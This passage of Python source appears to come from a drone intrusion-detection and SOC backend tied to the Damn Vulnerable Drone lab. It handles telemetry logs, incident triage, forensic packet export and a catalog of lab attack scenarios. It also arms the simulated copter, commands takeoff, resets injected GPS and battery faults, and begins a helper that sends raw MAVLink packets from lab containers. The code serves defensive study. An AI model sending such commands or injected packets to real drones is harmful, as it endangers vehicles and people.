                "msg_type": str(meta.get("msg_type") or "UNKNOWN"),
                "event_type": str(meta.get("msg_type") or "TELEMETRY"),
                "summary": f"{meta.get('proto', 'UDP')} {meta.get('msg_type')} ({meta.get('raw_len', 0)}B)",
                "alert_ids": [],
                "alert_rule_ids": [],
                "highest_severity": None,
                "fields": dict(meta.get("tshark_fields") or {}),
            })

    def get_realtime_logs(
        self,
        limit: int = 120,
        msg_type: Optional[str] = None,
        src_ip: Optional[str] = None,
        alerts_only: bool = False,
        since_seq: int = 0,
    ) -> dict:
        """Query the bounded realtime telemetry & TShark log ring buffer."""
        with self._lock:
            items = list(self.realtime_alert_logs) if alerts_only else list(self.realtime_logs)
        if since_seq > 0:
            items = [x for x in items if x["seq"] > since_seq]
        if msg_type:
            mt = msg_type.strip().upper()
            items = [x for x in items if (x.get("msg_type") or "").upper() == mt]
        if src_ip:
            si = src_ip.strip()
            items = [x for x in items if x.get("src_ip") == si or x.get("dst_ip") == si]
        lim = max(1, min(int(limit), 500))
        sliced = items[-lim:]
        return {
            "logs": sliced,
            "total": len(items),
            "latest_seq": self._realtime_log_seq,
        }

    def export_realtime_logs(self, fmt: str = "jsonl", **filters) -> tuple[str, str]:
        """Export realtime telemetry logs as JSONL or CSV."""
        rows = self.get_realtime_logs(limit=500, **filters)["logs"]
        if (fmt or "jsonl").lower() == "csv":
            buf = io.StringIO()
            cols = [
                "seq", "ts", "proto", "src_ip", "src_port", "src_host",
                "dst_ip", "dst_port", "sysid", "compid", "msgid", "msg_type",
                "raw_len", "alert_rule_ids", "highest_severity", "summary",
            ]
            writer = csv.DictWriter(buf, fieldnames=cols, extrasaction="ignore")
            writer.writeheader()
            for r in rows:
                row_copy = dict(r)
                row_copy["alert_rule_ids"] = "|".join(r.get("alert_rule_ids") or [])
                writer.writerow(row_copy)
            return buf.getvalue(), "text/csv"

        import json as _json
        return "\n".join(_json.dumps(r) for r in rows), "application/x-ndjson"

    def _update_telemetry(self, event: UAVEvent) -> None:
        """Update telemetry tracker from a live event."""
        t = self.telemetry
        t["last_event_time"] = event.timestamp

        is_non_fc_hb = event.event_type == "HEARTBEAT" and event.component_id not in (None, 0, 1)
        if event.system_id and not is_non_fc_hb:
            t["system_id"] = event.system_id
        if event.component_id and not is_non_fc_hb:
            t["component_id"] = event.component_id
        if event.event_type == "HEARTBEAT" and not is_non_fc_hb and event.flight_mode:
            t["flight_mode"] = event.flight_mode
        if event.event_type == "HEARTBEAT" and not is_non_fc_hb and event.armed is not None:
            t["armed"] = event.armed
        payload = event.raw_payload or {}
        # Only the fused vehicle position (GLOBAL_POSITION_INT -> GPS_POSITION)
        # defines where the vehicle is. GPS_RAW_INT carries the raw GPS antenna
        # altitude and MISSION_ITEM carries plan/home coordinates; letting
        # either overwrite the vehicle position made the displayed altitude
        # and map marker jump between different quantities.
        if (event.event_type == "GPS_POSITION" and event.position
                and "lat" in event.position and "lon" in event.position):
            t["position"] = {
                "lat": event.position["lat"],
                "lon": event.position["lon"],
                "alt": event.position.get("alt", 0.0),
            }
            t["last_position_time"] = event.timestamp
            if payload.get("time_boot_ms") is not None:
                try:
                    t["_last_boot_ms"] = max(int(t.get("_last_boot_ms") or 0), int(payload["time_boot_ms"]))
                except (TypeError, ValueError):
                    pass
            if payload.get("relative_alt") is not None:
                t["relative_alt"] = payload["relative_alt"]
            if event.velocity:
                t["velocity"] = dict(event.velocity)
        if event.event_type == "VFR_HUD":
            for key, src in (("groundspeed", "groundspeed"),
                             ("airspeed", "airspeed"),
                             ("climb_rate", "climb")):
                if payload.get(src) is not None:
                    t[key] = payload[src]
        if event.heading is not None:
            t["heading"] = event.heading
        if event.gps_quality:
            t["gps_quality"] = dict(event.gps_quality)
        if event.battery:
            t["battery"] = dict(event.battery)
        if event.attitude:
            t["attitude"] = dict(event.attitude)
        # Every UAVEvent carries the model default mission_state="IDLE"; only
        # MISSION_CURRENT (-> MISSION_STATE) actually reports the mission state.
        if event.event_type == "MISSION_STATE" and event.mission_state:
            t["mission_state"] = event.mission_state
            seq = event.mission_state[2:].lstrip("_") if event.mission_state.startswith("WP") else ""
            if seq.isdigit():
                t["current_waypoint"] = int(seq)
        if event.event_type == "HEARTBEAT" and not is_non_fc_hb:
            t["last_heartbeat_time"] = event.timestamp

    def _buffer_event(self, event: UAVEvent, source_ip: str = "127.0.0.1",
                      source_port: int = 0, source_host: str = "localhost") -> None:
        """Add event to bounded buffer (newest first)."""
        entry = {
            "event_id": event.event_id,
            "timestamp": event.timestamp,
            "event_type": event.event_type,
            "message_type": event.message_type,
            "source": event.source,
            "source_ip": source_ip,
            "source_port": source_port,
            "source_host": source_host,
            "severity": event.severity,
            "flight_mode": event.flight_mode,
            "armed": event.armed,
            "position": event.position,
            "velocity": event.velocity,
            "heading": event.heading,
            "gps_quality": event.gps_quality,
            "battery": event.battery,
            "attitude": event.attitude,
            "mission_state": event.mission_state,
            "system_id": event.system_id,
            "component_id": event.component_id,
        }
        self.event_buffer.insert(0, entry)
        if len(self.event_buffer) > self.event_buffer_max:
            self.event_buffer.pop()

    def get_telemetry(self) -> dict:
        """Return current telemetry snapshot."""
        snapshot = dict(self.telemetry)
        home = getattr(self.listener, "home_position", None) if self.listener else None
        if not home and self.tshark_stream:
            home = self.tshark_stream.home_position
        if home:
            snapshot["home"] = dict(home)
        return snapshot

    def get_events(self, limit: int = 50) -> List[dict]:
        """Return recent events (newest first)."""
        return self.event_buffer[:limit]

    def get_listener_uptime(self) -> float:
        """Return listener uptime in seconds."""
        if self.listener_start_time is None:
            return 0.0
        return time.time() - self.listener_start_time

    def get_mission_state(self) -> dict:
        """Return current mission state from the engine."""
        l3 = self.engine.level3
        pos = self.telemetry.get("position") or {}
        return {
            "mission_state": self.telemetry.get("mission_state"),
            "current_waypoint": self.telemetry.get("current_waypoint"),
            "flight_phase": l3.get_flight_phase(),
            "planned_waypoints": len(l3.planned_waypoints),
            "waypoints": [
                {"lat": wp[0], "lon": wp[1], "alt": wp[2]}
                for wp in l3.planned_waypoints
            ],
            "current_position": pos,
            "deviation_m": l3._calculate_mission_deviation(pos) if pos and "lat" in pos and "lon" in pos and l3.planned_waypoints else None,
            "in_deviation_episode": l3.in_deviation_episode,
        }

    def get_rules_status(self) -> dict:
        """Return status for all rules R001-R014."""
        from src.detection.specs import RULE_SPECS
        rules = []
        for rule_id in sorted(RULE_SPECS.keys()):
            spec = RULE_SPECS[rule_id]
            # Check if this rule has fired
            active_alerts = [a for a in self.alerts if a.rule_id == rule_id]
            last_alert = active_alerts[-1] if active_alerts else None
            rules.append({
                "rule_id": rule_id,
                "name": spec.name,
                "category": spec.category,
                "severity": spec.severity,
                "level": spec.level,
                "active": len(active_alerts) > 0,
                "alert_count": len(active_alerts),
                "last_alert_time": last_alert.timestamp if last_alert else 0.0,
                "acknowledged": any(a.alert_id in self.acknowledged_alerts for a in active_alerts),
            })
        return {"rules": rules, "total": len(rules)}

    def acknowledge_alert(self, alert_id: str) -> dict:
        """Acknowledge an alert by ID."""
        for alert in self.alerts:
            if alert.alert_id == alert_id:
                self.acknowledged_alerts.add(alert_id)
                triage = self.alert_triage.setdefault(
                    alert_id,
                    {"status": "OPEN", "analyst": None, "updated_at": time.time(), "notes": []},
                )
                if triage["status"] == "OPEN":
                    triage["status"] = "RESOLVED"
                    triage["updated_at"] = time.time()
                self._state_version += 1
                self._alert_version += 1
                return {"status": "acknowledged", "alert_id": alert_id}
        return {"status": "not_found", "alert_id": alert_id}

    def triage_alert(self, alert_id: str, status: str, analyst: str = "soc-analyst",
                     note: str = "") -> dict:
        """Update SOC triage lifecycle status and analyst notes for an alert."""
        norm_status = (status or "").strip().upper()
        if norm_status not in VALID_TRIAGE_STATUSES:
            return {"status": "invalid_status", "valid": list(VALID_TRIAGE_STATUSES)}

        target = next((a for a in self.alerts if a.alert_id == alert_id), None)
        if target is None:
            return {"status": "not_found", "alert_id": alert_id}

        now = time.time()
        triage = self.alert_triage.setdefault(
            alert_id,
            {"status": "OPEN", "analyst": None, "updated_at": now, "notes": []},
        )
        triage["status"] = norm_status
        triage["analyst"] = analyst or "soc-analyst"
        triage["updated_at"] = now
        if note and note.strip():
            triage["notes"].append({
                "timestamp": now,
                "analyst": triage["analyst"],
                "note": note.strip(),
            })

        if norm_status == "OPEN":
            self.acknowledged_alerts.discard(alert_id)
        else:
            self.acknowledged_alerts.add(alert_id)

        self._state_version += 1
        self._alert_version += 1
        return {"status": "updated", "alert_id": alert_id, "triage": dict(triage)}

    def _alert_triage_info(self, alert: SecurityAlert) -> dict:
        """Return triage record for an alert, respecting acknowledged_alerts."""
        triage = self.alert_triage.get(alert.alert_id)
        if triage is None:
            status = "RESOLVED" if alert.alert_id in self.acknowledged_alerts else "OPEN"
            return {"status": status, "analyst": None, "updated_at": alert.timestamp, "notes": []}
        return triage

    def get_soc_incidents(self, status: Optional[str] = None,
                          severity: Optional[str] = None) -> dict:
        """Correlate raw alerts into SOC incidents grouped by (drone_id, rule_id, category)."""
        cached = self._incidents_cache
        if cached is not None and cached[0] == self._alert_version:
            all_incidents = cached[1]
        else:
            grouped: Dict[tuple, dict] = {}
            for alert in self.alerts:
                triage = self._alert_triage_info(alert)
                meta = RULE_SOC_META.get(alert.rule_id, {})
                spec = RULE_SPECS.get(alert.rule_id)
                key = (alert.drone_id, alert.rule_id, alert.category)

                if key not in grouped:
                    grouped[key] = {
                        "incident_id": f"INC-{alert.drone_id}-{alert.rule_id}",
                        "drone_id": alert.drone_id,
                        "rule_id": alert.rule_id,
                        "rule_name": spec.name if spec else alert.rule_id,
                        "category": alert.category,
                        "tactic": meta.get("tactic", alert.category),
                        "technique": meta.get("technique", alert.rule_id),
                        "playbook": meta.get("playbook", alert.recommended_action),
                        "highest_severity": alert.severity,
                        "count": 0,
                        "open_count": 0,
                        "first_seen": alert.timestamp,
                        "last_seen": alert.timestamp,
                        "latest_alert_id": alert.alert_id,
                        "alert_ids": [],
                        "latest_description": alert.description,
                        "source_ips": set(),
                        "flight_session_id": (alert.supporting_data or {}).get("flight_session_id"),
                        "latest_source_ip": None,
                        "latest_source_port": None,
                        "latest_source_host": None,
                        "status": triage["status"],
                        "analyst": triage.get("analyst"),
                        "notes": list(triage.get("notes") or []),
                        "_latency_sum": 0.0,
                    }

                inc = grouped[key]
                inc["count"] += 1
                if triage["status"] == "OPEN":
                    inc["open_count"] += 1
                inc["first_seen"] = min(inc["first_seen"], alert.timestamp)
                inc["last_seen"] = max(inc["last_seen"], alert.timestamp)
                inc["latest_alert_id"] = alert.alert_id
                inc["latest_description"] = alert.description
                inc["alert_ids"].append(alert.alert_id)
                s_ip = (alert.supporting_data or {}).get("source_ip")
                s_port = (alert.supporting_data or {}).get("source_port")
                s_host = (alert.supporting_data or {}).get("source_host")
                if s_ip:
                    inc["source_ips"].add(s_ip)
                    inc["latest_source_ip"] = s_ip
                    inc["latest_source_port"] = s_port
                    inc["latest_source_host"] = s_host
                inc["status"] = triage["status"]
                inc["analyst"] = triage.get("analyst") or inc["analyst"]
                if triage.get("notes"):
                    inc["notes"] = list(triage["notes"])
                inc["_latency_sum"] += float(alert.detection_latency_ms or 0.0)
                if SEVERITY_RANK.get(alert.severity, 0) > SEVERITY_RANK.get(inc["highest_severity"], 0):
                    inc["highest_severity"] = alert.severity

            all_incidents = []
            for inc in grouped.values():
                count = max(inc["count"], 1)
                inc["avg_latency_ms"] = round(inc.pop("_latency_sum") / count, 3)
                inc["source_ips"] = sorted(inc["source_ips"])
                all_incidents.append(inc)

            all_incidents.sort(key=lambda x: (SEVERITY_RANK.get(x["highest_severity"], 0), x["last_seen"]), reverse=True)
            self._incidents_cache = (self._alert_version, all_incidents)

        status_u = status.upper() if status else None
        sev_u = severity.upper() if severity else None
        if not status_u and not sev_u:
            return {"incidents": all_incidents, "total": len(all_incidents)}

        filtered = [
            inc for inc in all_incidents
            if (not status_u or inc["status"] == status_u)
            and (not sev_u or inc["highest_severity"] == sev_u)
        ]
        return {"incidents": filtered, "total": len(filtered)}

    def _rule_detail_for(self, rule_id: str) -> dict:
        """Return full authoritative rule specification + SOC & DVD attack metadata."""
        spec = RULE_SPECS.get(rule_id)
        meta = RULE_SOC_META.get(rule_id, {})
        dvd_attacks = [dict(a) for a in DVD_ATTACK_CATALOG if a["rule_id"] == rule_id]
        if spec is None:
            return {
                "rule_id": rule_id,
                "name": rule_id,
                "tactic": meta.get("tactic", ""),
                "technique": meta.get("technique", rule_id),
                "playbook": meta.get("playbook", ""),
                "dvd_attacks": dvd_attacks,
            }
        return {
            "rule_id": spec.rule_id,
            "name": spec.name,
            "purpose": spec.purpose,
            "category": spec.category,
            "severity": spec.severity,
            "level": spec.level,
            "levels": list(spec.levels) or [spec.level],
            "base_confidence": spec.base_confidence,
            "trigger_event_types": list(spec.trigger_event_types),
            "required_fields": list(spec.required_fields),
            "optional_fields": list(spec.optional_fields),
            "algorithm": spec.algorithm,
            "thresholds": dict(spec.thresholds),
            "normal_condition": spec.normal_condition,
            "trigger_condition": spec.trigger_condition,
            "reason_codes": list(spec.reason_codes),
            "edge_cases": list(spec.edge_cases),
            "canonical_impl": spec.canonical_impl,
            "tactic": meta.get("tactic", spec.category),
            "technique": meta.get("technique", spec.rule_id),
            "playbook": meta.get("playbook", ""),
            "dvd_attacks": dvd_attacks,
        }

    def get_incident_forensics(
        self,
        incident_id: str,
        display_filter: str = "",
        log_source: str = "live",
        limit: int = 60,
    ) -> Optional[dict]:
        """Return full forensic drilldown: rule spec, triggered events/alerts, and tshark logs."""
        inc = next((i for i in self.get_soc_incidents()["incidents"] if i["incident_id"] == incident_id), None)
        if inc is None:
            return None

        matching_alerts = [
            a for a in self.alerts
            if a.drone_id == inc["drone_id"] and a.rule_id == inc["rule_id"] and a.category == inc["category"]
        ][-limit:]
        matching_alerts.reverse()

        triggered_alerts = []
        triggered_events = []
        seen_event_ids = set()
        for a in matching_alerts:
            triage = self._alert_triage_info(a)
            forensic = self.alert_forensics.get(a.alert_id) or {}
            ev_snap = forensic.get("event")
            if ev_snap and ev_snap.get("event_id") not in seen_event_ids:
                seen_event_ids.add(ev_snap.get("event_id"))
                triggered_events.append(ev_snap)
            triggered_alerts.append({
                "alert_id": a.alert_id,
                "timestamp": a.timestamp,
                "rule_id": a.rule_id,
                "category": a.category,
                "severity": a.severity,
                "confidence": a.confidence,
                "title": a.title,
                "description": a.description,
                "detection_latency_ms": a.detection_latency_ms,
                "indicators": list(a.indicators),
                "supporting_data": dict(a.supporting_data or {}),
                "reason_codes": list(forensic.get("reason_codes") or []),
                "supporting_features": dict(forensic.get("supporting_features") or {}),
                "detector_evidence": dict(forensic.get("detector_evidence") or {}),
                "trigger_event": ev_snap,
                "triage": triage,
            })

        tlog_path = self.get_mavproxy_tap().tlog_path
        pkts, active_src = self.wireshark.select_packets(
            source=log_source,
            source_ips=inc.get("source_ips") or [],
            min_ts=inc.get("first_seen"),
            max_ts=inc.get("last_seen"),
            limit=limit,
            tlog_path=tlog_path,
        )
        tshark_res = self.wireshark.dissect(pkts, display_filter=display_filter, limit=limit)
        tshark_res["source"] = active_src

        return {
            "incident": inc,
            "rule": self._rule_detail_for(inc["rule_id"]),
            "triggered_alerts": triggered_alerts,
            "triggered_events": triggered_events,
            "packet_logs": tshark_res,
        }

    def query_tshark_logs(
        self,
        display_filter: str = "",
        source_ip: Optional[str] = None,
        incident_id: Optional[str] = None,
        source: str = "live",
        limit: int = 80,
    ) -> dict:
        """Inspect live MAVLink capture or .tlog via tshark + mavlink_2_common.lua."""
        ips = [source_ip] if source_ip else []
        min_ts = None
        max_ts = None
        if incident_id:
            inc = next((i for i in self.get_soc_incidents()["incidents"] if i["incident_id"] == incident_id), None)
            if inc:
                if not ips:
                    ips = list(inc.get("source_ips") or [])
                min_ts = inc.get("first_seen")
                max_ts = inc.get("last_seen")
        tlog_path = self.get_mavproxy_tap().tlog_path
        pkts, active_src = self.wireshark.select_packets(
            source=source,
            source_ips=ips,
            min_ts=min_ts,
            max_ts=max_ts,
            limit=limit,
            tlog_path=tlog_path,
        )
        res = self.wireshark.dissect(pkts, display_filter=display_filter, limit=limit)
        res["source"] = active_src
        res["incident_id"] = incident_id
        return res

    def build_forensic_pcap(
        self,
        source_ip: Optional[str] = None,
        incident_id: Optional[str] = None,
        source: str = "live",
        limit: int = 300,
    ) -> bytes:
        """Export captured drone MAVLink frames as a Wireshark-ready PCAP."""
        ips = [source_ip] if source_ip else []
        min_ts = None
        max_ts = None
        if incident_id:
            inc = next((i for i in self.get_soc_incidents()["incidents"] if i["incident_id"] == incident_id), None)
            if inc:
                if not ips:
                    ips = list(inc.get("source_ips") or [])
                min_ts = inc.get("first_seen")
                max_ts = inc.get("last_seen")
        tlog_path = self.get_mavproxy_tap().tlog_path
        pkts, _ = self.wireshark.select_packets(
            source=source,
            source_ips=ips,
            min_ts=min_ts,
            max_ts=max_ts,
            limit=limit,
            tlog_path=tlog_path,
        )
        return self.wireshark.build_pcap(pkts)

    @staticmethod
    def get_lua_dissector_path():
        """Ensure and return path to ``mavlink_2_common.lua`` Wireshark dissector."""
        return ensure_lua_dissector()

    def get_source_ips(self) -> dict:
        """Return observed MAVLink packet source IPs, ports, host identities, and alert counts."""
        with self._lock:
            rows = []
            for rec in self.source_ip_stats.values():
                rows.append({
                    "ip": rec["ip"],
                    "host": rec["host"],
                    "ports": sorted(rec["ports"]),
                    "packet_count": rec["packet_count"],
                    "alert_count": rec["alert_count"],
                    "rules_triggered": sorted(rec["rules_triggered"]),
                    "first_seen": rec["first_seen"],
                    "last_seen": rec["last_seen"],
                    "last_sysid": rec["last_sysid"],
                    "is_attacker": rec["alert_count"] > 0,
                })
        rows.sort(key=lambda r: (r["alert_count"], r["packet_count"]), reverse=True)
        return {"sources": rows, "total": len(rows)}

    def get_soc_summary(
        self,
        drone_id: str = "UAV-01",
        incidents: Optional[List[dict]] = None,
        sources: Optional[List[dict]] = None,
    ) -> dict:
        """Return SOC-level posture, triage counts, event rate, and breakdowns."""
        inc_list = incidents if incidents is not None else self.get_soc_incidents()["incidents"]
        src_list = sources if sources is not None else self.get_source_ips()["sources"]
        status_counts = {s: 0 for s in VALID_TRIAGE_STATUSES}
        by_severity: Dict[str, int] = {}
        by_category: Dict[str, int] = {}
        by_rule: Dict[str, int] = {}
        latencies = []

        for inc in inc_list:
            status_counts[inc["status"]] = status_counts.get(inc["status"], 0) + 1
        for alert in self.alerts:
            by_severity[alert.severity] = by_severity.get(alert.severity, 0) + 1
            by_category[alert.category] = by_category.get(alert.category, 0) + 1
            by_rule[alert.rule_id] = by_rule.get(alert.rule_id, 0) + 1
            latencies.append(float(alert.detection_latency_ms or 0.0))

        now_wall = time.time()
        with self._lock:
            cutoff = now_wall - 10.0
            while self._recent_event_wall_times and self._recent_event_wall_times[0] < cutoff:
                self._recent_event_wall_times.popleft()
            eps = round(len(self._recent_event_wall_times) / 10.0, 2)

        risk = self.get_risk_score(drone_id)
        return {
            "drone_id": drone_id,
            "active_source": self.connection_string,
            "is_running": self.is_running,
            "total_events": self.message_count,
            "event_rate_eps": eps,
            "total_alerts": len(self.alerts),
            "total_incidents": len(inc_list),
            "incident_status": status_counts,
            "alerts_by_severity": by_severity,
            "alerts_by_category": by_category,
            "alerts_by_rule": by_rule,
            "source_ips": src_list,
            "avg_detection_latency_ms": round(sum(latencies) / len(latencies), 3) if latencies else 0.0,
            "risk_score": risk["score"],
            "risk_level": risk["level"],
        }

    def export_soc_report(self, fmt: str = "json") -> tuple[str, str]:
        """Export SOC incidents & alerts in JSON or CSV format. Returns (payload, media_type)."""
        incidents = self.get_soc_incidents()["incidents"]
        if (fmt or "json").lower() == "csv":
            buf = io.StringIO()
            fieldnames = [
                "incident_id", "drone_id", "rule_id", "rule_name", "tactic",
                "technique", "category", "highest_severity", "status", "count",
                "open_count", "avg_latency_ms", "first_seen", "last_seen",
                "latest_alert_id", "latest_description", "analyst", "playbook",
            ]
            writer = csv.DictWriter(buf, fieldnames=fieldnames, extrasaction="ignore")
            writer.writeheader()
            for inc in incidents:
                writer.writerow(inc)
            return buf.getvalue(), "text/csv"

        import json as _json
        payload = {
            "generated_at": time.time(),
            "summary": self.get_soc_summary(),
            "incidents": incidents,
            "alerts": self.get_alerts(limit=500),
        }
        return _json.dumps(payload, indent=2), "application/json"

    def get_dvd_status(self, max_age_s: float = 3.0) -> dict:
        """Probe wired Damn Vulnerable Drone host ports with a short TTL cache."""
        from src.config import config

        now = time.time()
        cached = self._dvd_status_cache
        if cached is not None and (now - cached[0]) < max_age_s and cached[1].get("active_ids_source") == self.connection_string:
            return cached[1]

        configured = config.dvd.get("ports") or [
            {"id": "simulator", "service": "DVD Simulator Console", "proto": "HTTP", "port": 8000, "target": "http://127.0.0.1:8000", "mavlink_conn": None, "role": "DVD Web Management"},
            {"id": "companion_web", "service": "DVD Companion Web UI", "proto": "HTTP", "port": 3000, "target": "http://127.0.0.1:3000", "mavlink_conn": None, "role": "Companion Web UI"},
            {"id": "companion_mavlink_tcp", "service": "DVD MAVLink Router (Companion)", "proto": "TCP", "port": 5760, "target": "127.0.0.1:5760", "mavlink_conn": "tcp:127.0.0.1:5760", "role": "MAVLink v2 TCP Server"},
            {"id": "fc_sitl_tcp", "service": "DVD Flight Controller SITL", "proto": "TCP", "port": 5762, "target": "127.0.0.1:5762", "mavlink_conn": "tcp:127.0.0.1:5762", "role": "FC SITL Serial0"},
            {"id": "ids_telemetry_udp", "service": "AeroShield SOC IDS Telemetry", "proto": "UDP", "port": 14550, "target": "0.0.0.0:14550", "mavlink_conn": "udp:0.0.0.0:14550", "role": "Primary IDS Feed"},
            {"id": "gcs_mavproxy_udp", "service": "DVD GCS MAVProxy", "proto": "UDP", "port": 14551, "target": "127.0.0.1:14551", "mavlink_conn": "udp:127.0.0.1:14551", "role": "GCS MAVProxy"},
            {"id": "qgc_udp", "service": "DVD QGroundControl Link", "proto": "UDP", "port": 14555, "target": "127.0.0.1:14555", "mavlink_conn": "udp:127.0.0.1:14555", "role": "QGroundControl v5.1.4"},
            {"id": "companion_mavlink_udp", "service": "DVD Companion MAVLink", "proto": "UDP", "port": 14540, "target": "127.0.0.1:14540", "mavlink_conn": "udp:127.0.0.1:14540", "role": "Companion Flask MAVLink"},
            {"id": "mavros_udp", "service": "DVD MAVROS Bridge", "proto": "UDP", "port": 14560, "target": "127.0.0.1:14560", "mavlink_conn": "udp:127.0.0.1:14560", "role": "ROS 2 MAVROS"},
            {"id": "rtsp_camera", "service": "DVD Onboard RTSP Camera", "proto": "TCP", "port": 554, "target": "rtsp://127.0.0.1:554", "mavlink_conn": None, "role": "RTSP Camera Stream"},
            {"id": "companion_ssh", "service": "DVD Companion SSH", "proto": "TCP", "port": 2223, "target": "ssh://127.0.0.1:2223", "mavlink_conn": None, "role": "Companion SSH"},
            {"id": "mavproxy_asterix_udp", "service": "DVD MAVProxy Asterix", "proto": "UDP", "port": 45454, "target": "127.0.0.1:45454", "mavlink_conn": None, "role": "MAVProxy Asterix"},
        ]

        dvd_ports = []
        for item in configured:
            entry = dict(item)
            proto = entry.get("proto", "TCP")
            port = int(entry["port"])
            if proto in ("TCP", "HTTP"):
                sock = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
                sock.settimeout(0.08)
                try:
                    entry["reachable"] = (sock.connect_ex(("127.0.0.1", port)) == 0)
                except OSError:
                    entry["reachable"] = False
                finally:
                    sock.close()
            else:
                entry["reachable"] = True
            dvd_ports.append(entry)

        result = {
            "ports": dvd_ports,
            "simulator_url": config.dvd.get("simulator_url", "http://127.0.0.1:8000"),
            "companion_url": config.dvd.get("companion_url", "http://127.0.0.1:3000"),
            "active_ids_source": self.connection_string,
            "dvd_network": self.dvd_client.discover_network(),
        }
        self._dvd_status_cache = (now, result)
        return result

    def _open_fc_link(self, target_tcp: str, source_system: int = 255):
        """Connect to DVD ArduCopter SITL (1:1), skipping companion/GCS heartbeats."""
        from pymavlink import mavutil

        master = mavutil.mavlink_connection(target_tcp, source_system=source_system)
        deadline = time.time() + 2.5
        found_fc = False
        while time.time() < deadline:
            hb = master.recv_match(type="HEARTBEAT", blocking=True, timeout=0.4)
            if hb is not None and hb.get_srcSystem() == 1 and hb.get_srcComponent() == 1:
                found_fc = True
                break
        master.target_system = 1
        master.target_component = 1
        if not found_fc:
            return master, False
        return master, True

    def _ensure_guided_flight(self, master) -> None:
        """Ensure DVD quadcopter is in GUIDED mode and airborne so Gazebo :8000 shows physical effects."""
        from pymavlink import mavutil

        master.mav.set_mode_send(1, mavutil.mavlink.MAV_MODE_FLAG_CUSTOM_MODE_ENABLED, mavutil.mavlink.COPTER_MODE_GUIDED)
        time.sleep(0.1)
        master.mav.command_long_send(
            1, 1, mavutil.mavlink.MAV_CMD_COMPONENT_ARM_DISARM, 0,
            1, 21196, 0, 0, 0, 0, 0,
        )
        time.sleep(0.2)
        if not self.telemetry.get("armed") or (self.telemetry.get("relative_alt") or 0) < 2.0:
            master.mav.command_long_send(
                1, 1, mavutil.mavlink.MAV_CMD_NAV_TAKEOFF, 0,
                0, 0, 0, 0, 0, 0, 15.0,
            )
            time.sleep(0.35)

    def _restore_sitl_faults(self, target_tcp: str = "tcp:127.0.0.1:5760",
                             clear_mission: bool = True) -> None:
        """Reset any injected SITL simulation fault parameters back to healthy defaults."""
        from pymavlink import mavutil

        if clear_mission:
            l3 = self.engine.level3
            l3.in_deviation_episode = False
            l3.episode_consistent_since = 0.0
            l3.planned_waypoints.clear()
            l3._mission_by_seq.clear()

        try:
            master, ok = self._open_fc_link(target_tcp)
            if ok:
                defaults = [
                    (b"SIM_GPS_DISABLE", 0.0),
                    (b"SIM_GPS_NUMSATS", 10.0),
                    (b"SIM_BATT_VOLTAGE", 12.6),
                    (b"SIM_GPS_GLITCH_X", 0.0),
                    (b"SIM_GPS_GLITCH_Y", 0.0),
                    (b"FENCE_ENABLE", 0.0),
                ]
                for pname, val in defaults:
                    master.mav.param_set_send(1, 1, pname, val, mavutil.mavlink.MAV_PARAM_TYPE_REAL32)
                if clear_mission:
                    master.waypoint_clear_all_send()
            master.close()
        except Exception:
            pass

    def trigger_dvd_action(self, action: str) -> dict:
        """Proxy a lifecycle/stage, fault reset, or QGC launch action to DVD Simulator Console."""
        import httpx
        from src.config import config

        allowed = {"stage1", "stage2", "stage3", "stage4", "reset", "qgc", "reset-faults"}
        act = (action or "").strip().lower()
        if act not in allowed:
            return {"status": "invalid_action", "valid": sorted(allowed)}

        if act == "reset-faults":
            self._restore_sitl_faults()
            return {"status": "ok", "action": act, "message": "SITL fault parameters restored to healthy defaults"}

        if act == "reset":
            self._restore_sitl_faults()

        sim_url = config.dvd.get("simulator_url", "http://127.0.0.1:8000").rstrip("/")
        try:
            resp = httpx.post(f"{sim_url}/{act}", timeout=45.0)
            if act == "stage1" and resp.status_code < 400:
                self.wire_dvd_telemetry()
                if self.mavproxy_tap is not None:
                    try:
                        self.mavproxy_tap.start(launch_container_mavproxy=False)
                    except Exception:
                        pass
            return {
                "status": "ok" if resp.status_code < 400 else "error",
                "action": act,
                "http_status": resp.status_code,
                "message": resp.text[:300] if act == "qgc" else f"DVD {act} triggered (HTTP {resp.status_code})",
            }
        except Exception as exc:
            return {"status": "error", "action": act, "detail": str(exc)}

    def wire_dvd_telemetry(self) -> dict:
        """Ensure DVD Companion Computer pushes telemetry to AeroShield (:14550/:14552) and QGC (:14555)."""
        import httpx
        from src.config import config

        comp_url = config.dvd.get("companion_url", "http://127.0.0.1:3000").rstrip("/")
        desired = [
            {"ip": "10.13.0.1", "port": 14550},
            {"ip": "10.13.0.1", "port": 14552},
            {"ip": "10.13.0.4", "port": 14555},
        ]
        try:
            existing = httpx.get(f"{comp_url}/telemetry/udp-destinations", timeout=5.0).json()
            # Remove NAT-rewritten 172.17.0.1:14550 if present so genuine 10.13.0.3 IP is observed
            for dest in existing:
                if dest.get("ip") == "172.17.0.1" and int(dest.get("port", 0)) == 14550:
                    try:
                        httpx.post(f"{comp_url}/telemetry/remove-udp-destination", json=dest, timeout=5.0)
                    except Exception:
                        pass
            existing_set = {(d.get("ip"), int(d.get("port", 0))) for d in existing}
            added = []
            for dest in desired:
                if (dest["ip"], dest["port"]) not in existing_set:
                    httpx.post(f"{comp_url}/telemetry/add-udp-destination", json=dest, timeout=5.0)
                    added.append(dest)
            return {"status": "wired", "added": added, "destinations": desired}
        except Exception as exc:
            return {"status": "error", "detail": str(exc)}

    def get_dvd_attacks(self) -> dict:
        """Return catalog of all 14 DVD attack scenarios with live detection status and official DVD walkthrough refs."""
        alerts_by_rule: Dict[str, List[SecurityAlert]] = {}
        for alert in self.alerts:
            alerts_by_rule.setdefault(alert.rule_id, []).append(alert)

        sol_meta = get_dvd_solution_metadata()
        attacks = []
        for item in DVD_ATTACK_CATALOG:
            entry = dict(item)
            if item["id"] in sol_meta:
                entry.update(sol_meta[item["id"]])
            matched = alerts_by_rule.get(item["rule_id"], [])
            latest = matched[-1] if matched else None
            entry["detected"] = len(matched) > 0
            entry["alert_count"] = len(matched)
            entry["detected_source_ips"] = sorted({
                (a.supporting_data or {}).get("source_ip", "127.0.0.1") for a in matched
            })
            entry["latest_source_ip"] = (latest.supporting_data or {}).get("source_ip") if latest else None
            entry["latest_source_host"] = (latest.supporting_data or {}).get("source_host") if latest else None
            entry["latest_alert_time"] = latest.timestamp if latest else None
            attacks.append(entry)
        return {"attacks": attacks, "total": len(attacks)}

    def _send_mavlink_from_container(self, container: str, packets: List[bytes],
                                     target_ip: str = "10.13.0.1", target_port: int = 14550,
                                     delay_s: float = 0.05) -> dict:
        """Transmit raw MAVLink packets from inside a DVD Docker container so genuine container IPs arrive."""
        import json as _json
        import subprocess

        hex_list = [pkt.hex() for pkt in packets]
